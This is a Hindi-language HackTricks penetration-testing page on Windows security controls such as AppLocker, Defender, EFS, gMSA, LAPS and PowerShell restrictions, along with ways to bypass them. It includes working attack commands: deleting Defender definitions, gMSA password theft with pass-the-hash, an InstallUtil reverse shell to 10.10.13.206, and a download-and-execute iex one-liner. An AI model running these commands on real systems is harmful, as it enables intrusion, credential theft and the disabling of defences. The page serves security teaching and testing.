# <span class="translation-source-anchor" id="windows-security-controls"></span>Windows सुरक्षा नियंत्रण

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>AppLocker नीति

एप्लिकेशन श्वेतसूची, स्वीकृत सॉफ़्टवेयर एप्लिकेशन या निष्पादन योग्य फ़ाइलों की सूची होती है, जिन्हें किसी सिस्टम पर मौजूद रहने और चलने की अनुमति होती है। इसका उद्देश्य किसी संगठन की विशिष्ट व्यावसायिक आवश्यकताओं के अनुरूप न होने वाले हानिकारक मैलवेयर और गैर-अनुमोदित सॉफ़्टवेयर से परिवेश की रक्षा करना है।

[AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker), Microsoft का **एप्लिकेशन श्वेतसूची समाधान** है और सिस्टम प्रशासकों को इस पर नियंत्रण देता है कि **उपयोगकर्ता कौन-से एप्लिकेशन और फ़ाइलें चला सकते हैं**। यह निष्पादन योग्य फ़ाइलों, स्क्रिप्ट, Windows इंस्टॉलर फ़ाइलों, DLL, पैकेज किए गए ऐप और पैकेज किए गए ऐप इंस्टॉलर पर **सूक्ष्म नियंत्रण** देता है।\
संगठनों के लिए आम तौर पर **cmd.exe और PowerShell.exe को ब्लॉक करना** और कुछ डायरेक्टरी में लिखने की पहुँच रोकना आम है, **लेकिन इन सभी पाबंदियों को दरकिनार किया जा सकता है**।

### <span class="translation-source-anchor" id="check"></span>जाँच

देखें कि कौन-सी फ़ाइलें/एक्सटेंशन ब्लैकलिस्ट/श्वेतसूची में हैं:

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

इस रजिस्ट्री पथ में AppLocker द्वारा लागू किए गए कॉन्फ़िगरेशन और नीतियाँ मौजूद हैं। इससे सिस्टम पर लागू नियमों के मौजूदा सेट की समीक्षा की जा सकती है:

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>बाइपास

- AppLocker नीति को दरकिनार करने के लिए उपयोगी **लिखने योग्य फ़ोल्डर** : यदि AppLocker `C:\Windows\System32` या `C:\Windows` के भीतर किसी भी चीज़ को चलाने की अनुमति देता है, तो ऐसे **लिखने योग्य फ़ोल्डर** मौजूद हैं जिनका उपयोग करके आप **इसे दरकिनार** कर सकते हैं।

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- आमतौर पर **विश्वसनीय** [**"LOLBAS's"**](https://lolbas-project.github.io/) बाइनरी भी AppLocker को दरकिनार करने में उपयोगी हो सकती हैं।
- **खराब तरीके से लिखे गए नियमों को भी दरकिनार किया जा सकता है**
  - उदाहरण के लिए, **`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`**, आप कहीं भी **`allowed` नाम का फ़ोल्डर** बना सकते हैं और उसे अनुमति मिल जाएगी।
  - संगठन अक्सर **`%System32%\WindowsPowerShell\v1.0\powershell.exe` निष्पादन योग्य फ़ाइल को ब्लॉक करने** पर ध्यान देते हैं, लेकिन **अन्य** [**PowerShell निष्पादन योग्य फ़ाइलों के स्थानों**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations) को भूल जाते हैं, जैसे `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` या `PowerShell_ISE.exe`।
- सिस्टम पर पड़ने वाले अतिरिक्त भार और कुछ भी खराब न हो, यह सुनिश्चित करने के लिए आवश्यक परीक्षण की मात्रा के कारण **DLL प्रवर्तन बहुत कम ही सक्षम किया जाता है**। इसलिए, **बैकडोर के रूप में DLL का उपयोग AppLocker को दरकिनार करने में मदद करेगा**।
- आप किसी भी प्रक्रिया में **Powershell कोड चलाने** और AppLocker को दरकिनार करने के लिए [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) या [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) का उपयोग कर सकते हैं। अधिक जानकारी के लिए देखें: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)।<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>क्रेडेंशियल संग्रहण

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>सुरक्षा खाता प्रबंधक (SAM)

इस फ़ाइल में स्थानीय क्रेडेंशियल मौजूद होते हैं; पासवर्ड हैश किए हुए होते हैं।

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>स्थानीय सुरक्षा प्राधिकरण (LSA) - LSASS

**क्रेडेंशियल** (हैश किए गए) सिंगल साइन-ऑन के लिए इस सबसिस्टम की **मेमोरी** में **सहेजे** जाते हैं।\
**LSA** स्थानीय **सुरक्षा नीति** (पासवर्ड नीति, उपयोगकर्ता अनुमतियाँ...), **प्रमाणीकरण**, **एक्सेस टोकन**... का प्रबंधन करता है।\
स्थानीय लॉगिन के लिए LSA, **SAM** फ़ाइल में दिए गए क्रेडेंशियल **जाँचेगा** और डोमेन उपयोगकर्ता को प्रमाणित करने के लिए **डोमेन कंट्रोलर** से **संपर्क करेगा**।

**क्रेडेंशियल** **LSASS प्रक्रिया** के अंदर **सहेजे** जाते हैं: Kerberos टिकट, NT और LM हैश, आसानी से डिक्रिप्ट किए जा सकने वाले पासवर्ड।

### <span class="translation-source-anchor" id="lsa-secrets"></span>LSA सीक्रेट्स

LSA डिस्क पर कुछ क्रेडेंशियल सहेज सकता है:

- Active Directory के कंप्यूटर खाते का पासवर्ड (डोमेन कंट्रोलर से संपर्क न हो पाने की स्थिति में)।
- Windows सेवाओं के खातों के पासवर्ड
- शेड्यूल किए गए कार्यों के पासवर्ड
- अन्य (IIS अनुप्रयोगों के पासवर्ड...)

### NTDS.dit

यह Active Directory का डेटाबेस है। यह केवल डोमेन कंट्रोलर में मौजूद होता है।

## <span class="translation-source-anchor" id="defender"></span>डिफेंडर

[**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender) एक एंटीवायरस है, जो Windows 10 और Windows 11 के साथ-साथ Windows Server के संस्करणों में भी उपलब्ध है। यह **`WinPEAS`** जैसे सामान्य पेंटेस्टिंग टूल को **ब्लॉक** करता है। हालाँकि, इन सुरक्षा उपायों को **बायपास करने के तरीके** मौजूद हैं।

### <span class="translation-source-anchor" id="check-1"></span>जाँच

**Defender** की **स्थिति** जाँचने के लिए, आप PS cmdlet **`Get-MpComputerStatus`** चला सकते हैं (यह जानने के लिए कि यह सक्रिय है या नहीं, **`RealTimeProtectionEnabled`** का मान जाँचें):

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

इसे एन्यूमरेट करने के लिए आप यह भी चला सकते हैं:

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>एन्क्रिप्टेड फ़ाइल सिस्टम (EFS)

EFS एन्क्रिप्शन के माध्यम से फ़ाइलों को सुरक्षित करता है। इसमें **सिमेट्रिक कुंजी** का उपयोग होता है, जिसे **फ़ाइल एन्क्रिप्शन कुंजी (FEK)** कहा जाता है। यह कुंजी उपयोगकर्ता की **सार्वजनिक कुंजी** से एन्क्रिप्ट की जाती है और एन्क्रिप्ट की गई फ़ाइल की $EFS **वैकल्पिक डेटा स्ट्रीम** में संग्रहीत होती है। डिक्रिप्शन की आवश्यकता होने पर, उपयोगकर्ता के डिजिटल प्रमाणपत्र की संबंधित **निजी कुंजी** का उपयोग $EFS स्ट्रीम से FEK को डिक्रिप्ट करने के लिए किया जाता है। अधिक जानकारी [यहाँ](https://en.wikipedia.org/wiki/Encrypting_File_System) मिल सकती है।

**उपयोगकर्ता द्वारा शुरू किए बिना डिक्रिप्शन की स्थितियों** में शामिल हैं:

- जब फ़ाइलों या फ़ोल्डरों को किसी गैर-EFS फ़ाइल सिस्टम, जैसे [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table), में ले जाया जाता है, तो उन्हें अपने-आप डिक्रिप्ट कर दिया जाता है।
- SMB/CIFS प्रोटोकॉल के ज़रिए नेटवर्क पर भेजी गई एन्क्रिप्टेड फ़ाइलों को ट्रांसमिशन से पहले डिक्रिप्ट कर दिया जाता है।

यह एन्क्रिप्शन विधि मालिक को एन्क्रिप्टेड फ़ाइलों तक **पारदर्शी पहुँच** देती है। हालाँकि, केवल मालिक का पासवर्ड बदलकर लॉग इन करने से डिक्रिप्शन संभव नहीं होगा।

**मुख्य बातें**:

- EFS एक सममित FEK का उपयोग करता है, जिसे उपयोगकर्ता की सार्वजनिक कुंजी से एन्क्रिप्ट किया जाता है।
- FEK तक पहुँचने के लिए डिक्रिप्शन में उपयोगकर्ता की निजी कुंजी का उपयोग होता है।
- कुछ विशेष स्थितियों में अपने-आप डिक्रिप्शन होता है, जैसे FAT32 में कॉपी करने या नेटवर्क पर भेजने पर।
- मालिक बिना किसी अतिरिक्त चरण के एन्क्रिप्टेड फ़ाइलों तक पहुँच सकता है।

### <span class="translation-source-anchor" id="check-efs-info"></span>EFS की जानकारी जाँचें

जाँचें कि क्या किसी **उपयोगकर्ता** ने इस **सेवा** का **उपयोग** किया है; देखें कि यह पथ मौजूद है या नहीं:`C:\users\<username>\appdata\roaming\Microsoft\Protect`

cipher /c \<file> का उपयोग करके जाँचें कि फ़ाइल तक **किसकी** **पहुँच** है\
किसी फ़ोल्डर के अंदर सभी फ़ाइलों को **एन्क्रिप्ट** और **डिक्रिप्ट** करने के लिए `cipher /e` और `cipher /d` का भी उपयोग किया जा सकता है

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>EFS फ़ाइलों को डिक्रिप्ट करना

#### <span class="translation-source-anchor" id="being-authority-system"></span>सिस्टम अथॉरिटी बनना

इस तरीके के लिए ज़रूरी है कि **पीड़ित उपयोगकर्ता** होस्ट पर कोई **प्रोसेस** **चला रहा हो**। अगर ऐसा है, तो `meterpreter` सेशन का उपयोग करके आप उपयोगकर्ता की प्रोसेस के टोकन की नकल कर सकते हैं (`incognito` से `impersonate_token`)। या आप सीधे उपयोगकर्ता की प्रोसेस में `migrate` कर सकते हैं।

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>उपयोगकर्ता का पासवर्ड जानना

Mimikatz दस्तावेज़ में बताया गया है कि उपयोगकर्ता का प्रमाणपत्र/निजी कुंजी सामग्री कैसे आयात करें और पासवर्ड ज्ञात होने पर EFS-सुरक्षित फ़ाइलों को कैसे डिक्रिप्ट करें।<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>ग्रुप मैनेज्ड सर्विस अकाउंट (gMSA)

Microsoft ने IT इन्फ्रास्ट्रक्चर में सर्विस अकाउंट का प्रबंधन आसान बनाने के लिए **ग्रुप मैनेज्ड सर्विस अकाउंट (gMSA)** विकसित किए। पारंपरिक सर्विस अकाउंट के विपरीत, जिनमें अक्सर "**पासवर्ड कभी समाप्त न हो**" सेटिंग सक्षम होती है, gMSA अधिक सुरक्षित और प्रबंधनीय समाधान प्रदान करते हैं:

- **स्वचालित पासवर्ड प्रबंधन**: gMSA एक जटिल, 240-वर्णों वाले पासवर्ड का उपयोग करते हैं, जो डोमेन या कंप्यूटर नीति के अनुसार अपने-आप बदलता है। यह प्रक्रिया Microsoft की Key Distribution Service (KDC) द्वारा संभाली जाती है, जिससे पासवर्ड को मैन्युअल रूप से अपडेट करने की ज़रूरत नहीं रहती।
- **बेहतर सुरक्षा**: इन खातों को लॉक नहीं किया जा सकता और इनका उपयोग इंटरैक्टिव लॉगिन के लिए नहीं किया जा सकता, जिससे उनकी सुरक्षा बढ़ती है।
- **कई होस्ट के लिए समर्थन**: gMSA को कई होस्ट पर साझा किया जा सकता है, इसलिए ये कई सर्वरों पर चलने वाली सेवाओं के लिए उपयुक्त हैं।
- **निर्धारित कार्य क्षमता**: प्रबंधित सेवा खातों के विपरीत, gMSA निर्धारित कार्य चला सकते हैं।
- **SPN प्रबंधन को सरल बनाना**: कंप्यूटर के sAMaccount विवरण या DNS नाम में बदलाव होने पर सिस्टम स्वचालित रूप से Service Principal Name (SPN) को अपडेट करता है, जिससे SPN प्रबंधन सरल हो जाता है।

gMSA के पासवर्ड LDAP प्रॉपर्टी _**msDS-ManagedPassword**_ में संग्रहीत होते हैं और Domain Controllers (DCs) द्वारा हर 30 दिन में स्वचालित रूप से रीसेट किए जाते हैं। यह पासवर्ड, [MSDS-MANAGEDPASSWORD_BLOB](https://docs.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e) नाम से जाना जाने वाला एक एन्क्रिप्टेड डेटा ब्लॉब, केवल अधिकृत व्यवस्थापक और वे सर्वर ही प्राप्त कर सकते हैं जिन पर gMSA इंस्टॉल किए गए हैं, जिससे सुरक्षित वातावरण सुनिश्चित होता है। इस जानकारी तक पहुँचने के लिए LDAPS जैसे सुरक्षित कनेक्शन की आवश्यकता होती है, या कनेक्शन को 'Sealing & Secure' के साथ प्रमाणित करना आवश्यक है।

![gMSA पासवर्ड प्राप्त करने के लिए NTLM प्रमाणीकरण को रिले करना](../../images/asd1.png)<sup>[[1]](#references)</sup>

आप यह पासवर्ड [**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader)**:**<sup>[[2]](#references)</sup> से पढ़ सकते हैं

```
/GMSAPasswordReader --AccountName jkohler
```

[**अभिलेखागार में उपलब्ध मूल शोध में अधिक जानकारी पाएँ**](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/)।<sup>[[1]](#references)</sup>

वही शोध बताता है कि **NTLM रिले हमला** किस तरह **gMSA पासवर्ड** प्राप्त कर सकता है, बशर्ते रिले किया गया principal `msDS-ManagedPassword` पढ़ने के लिए अधिकृत हो।<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="abusing-acl-chaining-to-read-gmsa-managed-password-genericall---readgmsapassword"></span>gMSA प्रबंधित पासवर्ड पढ़ने के लिए ACL चेनिंग का दुरुपयोग (GenericAll -> ReadGMSAPassword)

कई परिवेशों में, कम विशेषाधिकार वाले उपयोगकर्ता गलत तरीके से कॉन्फ़िगर किए गए ऑब्जेक्ट ACL का दुरुपयोग करके DC से समझौता किए बिना gMSA सीक्रेट तक पहुँच बना सकते हैं:<sup>[[3]](#references)</sup>

- आपके नियंत्रण वाला कोई समूह (उदाहरण के लिए, GenericAll/GenericWrite के ज़रिए) किसी gMSA पर `ReadGMSAPassword` अधिकार प्राप्त करता है।
- खुद को उस समूह में जोड़कर, आप LDAP के ज़रिए gMSA के `msDS-ManagedPassword` ब्लॉब को पढ़ने का अधिकार प्राप्त करते हैं और उपयोग योग्य NTLM क्रेडेंशियल निकाल सकते हैं।

सामान्य कार्यप्रवाह:

1) BloodHound से पथ खोजें और अपने शुरुआती पहुँच वाले principals को Owned के रूप में चिह्नित करें। इस तरह के किनारों को ढूँढ़ें:
   - GroupA GenericAll -> GroupB; GroupB ReadGMSAPassword -> gMSA

2) जिस मध्यवर्ती समूह पर आपका नियंत्रण है, उसमें खुद को जोड़ें (bloodyAD के साथ उदाहरण):

```bash
bloodyAD --host <DC.FQDN> -d <domain> -u <user> -p <pass> add groupMember <GroupWithReadGmsa> <user>
```

3) LDAP के ज़रिए gMSA का प्रबंधित पासवर्ड पढ़ें और NTLM हैश निकालें। NetExec `msDS-ManagedPassword` को निकालने और उसे NTLM में बदलने की प्रक्रिया स्वचालित करता है:

```bash
# Shows PrincipalsAllowedToReadPassword and computes NTLM automatically
netexec ldap <DC.FQDN> -u <user> -p <pass> --gmsa
# Account: mgtsvc$  NTLM: edac7f05cded0b410232b7466ec47d6f
```

4) NTLM हैश का उपयोग करके gMSA के रूप में प्रमाणित करें (सादे-पाठ पासवर्ड की आवश्यकता नहीं)। यदि खाता Remote Management Users समूह में है, तो WinRM सीधे काम करेगा:

```bash
# SMB / WinRM as the gMSA using the NT hash
netexec smb   <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
netexec winrm <DC.FQDN> -u 'mgtsvc$' -H <NTLM>
```

Notes:
- `msDS-ManagedPassword` को पढ़ने के लिए LDAP में sealing आवश्यक है (जैसे, LDAPS/sign+seal)। टूल यह काम अपने आप करते हैं।
- gMSA को अक्सर WinRM जैसे स्थानीय अधिकार दिए जाते हैं; पार्श्व गति की योजना बनाने के लिए समूह सदस्यता (जैसे, Remote Management Users) की पुष्टि करें।
- यदि आपको केवल NTLM स्वयं निकालने के लिए ब्लॉब चाहिए, तो MSDS-MANAGEDPASSWORD_BLOB संरचना देखें।

एक अन्य ACL मार्ग स्वयं gMSA ऑब्जेक्ट पर लिखने का अधिकार देना है। `msDS-GroupMSAMembership` वह सुरक्षा डिस्क्रिप्टर है जिसका उपयोग यह तय करने के लिए किया जाता है कि कौन-से principals प्रबंधित पासवर्ड प्राप्त कर सकते हैं। इसका स्कीमा GUID `888eedd6-ce04-df40-b462-b8a50e41ba38` है। आपके नियंत्रण वाले किसी समूह के लिए उस एट्रिब्यूट पर सटीक `WriteProperty` ACE, रीडर सूची बदलने का एक संभावित तरीका हो सकता है; यह पहले से रीडर के रूप में सूचीबद्ध होने से अलग है। इस मार्ग को उपयोग योग्य मानने से पहले पूरे DACL, deny और inherited ACEs, और प्रभावी अनुमतियों की पुष्टि करें। पासवर्ड पढ़ने का प्रयास करने से पहले नए समूह सदस्यत्व के लिए टोकन/सेशन को भी रीफ़्रेश करना होगा।<sup>[[7]](#references)</sup>



## LAPS

**Local Administrator Password Solution (LAPS)**, जिसे [Microsoft](https://www.microsoft.com/en-us/download/details.aspx?id=46899) से डाउनलोड किया जा सकता है, स्थानीय Administrator पासवर्ड के प्रबंधन को सक्षम करता है। ये पासवर्ड **यादृच्छिक**, विशिष्ट और **नियमित रूप से बदले जाने वाले** होते हैं तथा Active Directory में केंद्रीय रूप से संग्रहीत किए जाते हैं। इन पासवर्ड तक पहुँच ACL के ज़रिए केवल अधिकृत उपयोगकर्ताओं तक सीमित होती है। पर्याप्त अनुमतियाँ मिलने पर, स्थानीय admin पासवर्ड पढ़ने की क्षमता प्रदान की जाती है।


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>PS सीमित भाषा मोड

PowerShell [**Constrained Language Mode**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/) उन कई सुविधाओं को **बंद कर देता है** जो PowerShell का प्रभावी ढंग से उपयोग करने के लिए ज़रूरी हैं, जैसे COM ऑब्जेक्ट को ब्लॉक करना, केवल स्वीकृत .NET प्रकारों की अनुमति देना, XAML-आधारित वर्कफ़्लो, PowerShell क्लास और अन्य सुविधाएँ।

### <span class="translation-source-anchor" id="check-2"></span>**जाँचें**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>बायपास

```bash
#Easy bypass
Powershell -version 2
```

Windows के मौजूदा संस्करणों में वह बायपास अब काम नहीं करता, लेकिन आप [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM) का इस्तेमाल कर सकते हैं।\
**इसे कंपाइल करने के लिए आपको शायद** **यह करना होगा:** _**संदर्भ जोड़ें**_ -> _ब्राउज़ करें_ ->_ब्राउज़ करें_ -> जोड़ें `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` और **प्रोजेक्ट को .Net4.5 में बदलें**।

#### <span class="translation-source-anchor" id="direct-bypass"></span>सीधा बायपास:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>रिवर्स शेल:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

आप किसी भी प्रक्रिया में Powershell कोड **निष्पादित** करने और constrained mode को बायपास करने के लिए [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) या [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) का इस्तेमाल कर सकते हैं। अधिक जानकारी के लिए देखें: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)।<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>PS निष्पादन नीति

डिफ़ॉल्ट रूप से यह **restricted** पर सेट होती है। इस नीति को बायपास करने के मुख्य तरीके:

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

और जानकारी [यहाँ](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/) मिल सकती है<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>सुरक्षा सहायता प्रदाता इंटरफ़ेस (SSPI)

यह उपयोगकर्ताओं को प्रमाणित करने के लिए इस्तेमाल किया जा सकने वाला API है।

SSPI दो संचाररत मशीनों के लिए उपयुक्त प्रमाणीकरण प्रोटोकॉल चुनता है और उपलब्ध होने पर Kerberos को प्राथमिकता देता है। ये प्रोटोकॉल Security Support Providers (SSPs) द्वारा लागू किए जाते हैं, जिन्हें Windows पर DLL के रूप में इंस्टॉल किया जाता है; दोनों पक्षों को सहमत प्रदाता का समर्थन करना चाहिए।

### <span class="translation-source-anchor" id="main-ssps"></span>मुख्य SSPs

- **Kerberos**: पसंदीदा प्रोटोकॉल
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** और **NTLMv2**: अनुकूलता के कारण
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**: वेब सर्वर और LDAP; पासवर्ड MD5 हैश के रूप में
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**: SSL और TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**: उपयोग किए जाने वाले प्रोटोकॉल (Kerberos या NTLM) पर बातचीत के लिए इसका उपयोग किया जाता है; डिफ़ॉल्ट Kerberos है।
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>बातचीत में कई विधियाँ या केवल एक विधि प्रस्तावित की जा सकती है।

<a id="uac"></a>

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC - उपयोगकर्ता खाता नियंत्रण

[उपयोगकर्ता खाता नियंत्रण (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) एक ऐसी सुविधा है जो **उन्नत गतिविधियों के लिए सहमति का संकेत** देती है।


{{#ref}}
uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [gMSA के लिए रिले करना – cube0x0 (Internet Archive)](https://web.archive.org/web/20200724233424/https://cube0x0.github.io/Relaying-for-gMSA/)
- [2] [GMSAPasswordReader](https://github.com/rvazarkar/GMSAPasswordReader)
- [3] [HTB Sendai – 0xdf: WinRM तक अधिकारों की चेनिंग के माध्यम से gMSA](https://0xdf.gitlab.io/2025/08/28/htb-sendai.html)
- [4] [darthsidious – AppLocker और PowerShell Constrained Language Mode को बायपास करना](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [5] [NetSPI – PowerShell Execution Policy को बायपास करने के 15 तरीके](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [6] [कैसे करें ~ EFS फ़ाइलों को डिक्रिप्ट करना](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [7] [Microsoft - ms-DS-GroupMSAMembership एट्रिब्यूट](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)

{{#include ../../banners/hacktricks-training.md}}
